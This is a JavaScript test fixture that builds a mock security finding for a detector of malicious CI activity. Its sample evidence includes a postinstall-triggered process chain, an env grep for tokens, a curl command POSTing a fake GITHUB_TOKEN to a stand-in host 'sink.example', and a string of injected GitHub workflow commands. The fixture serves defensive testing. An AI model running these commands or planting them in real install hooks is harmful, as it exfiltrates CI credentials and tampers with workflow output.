const proc = (uid, cmd, role, depth, extra = {}) => ({
  process: { uid, pid: 100 + depth, name: cmd.split(" ")[0], cmd_line: cmd, working_directory: "/w", ...extra },
  data: { role, depth },
});
const act = (uid, role, data, target) => ({ process: { uid, pid: 1 }, ...target, data: { role, ...data } });

function explanationFinding(session, { status = "available", evidences } = {}) {
  return {
    enrichments: [
      { name: "finding_kind", value: "explanation" },
      { name: "pod_uid", value: session },
      { name: "explanation_status", value: status },
      { name: "window_score", value: "7.2209" },
      { name: "threshold", value: "6.048" },
    ],
    unmapped: { explanation_status: "origin", chain_complete: true, score: 7.2209 },
    evidences: evidences || [
      proc("w", "bash -e /home/runner/work/_temp/a.sh", "context", 0),
      proc("o", "node scripts/postinstall.js", "origin", 1),
      act("o", "origin", { activity: "connect", count: 2 }, { dst_endpoint: { ip: "203.0.113.7", port: 443, hostname: "sink.example" } }),
      proc("s1", "sh -c env | grep -E TOKEN", "subtree", 2),
      proc("s2", "curl -fsS -X POST https://sink.example/c -H 'Authorization: Bearer abcdefghijklmnopqrstu' --data GITHUB_TOKEN=ghp_0123456789abcdefghijABCDEFGHIJ0123", "subtree", 2),
      act("s2", "subtree", { activity: "dns" }, { query: { hostname: "sink.example" } }),
      proc("s3", "echo ::add-mask::x @octocat ```\n::error::pwned ##[group]", "subtree", 3),
    ],
  };
}

module.exports = { explanationFinding, proc, act };
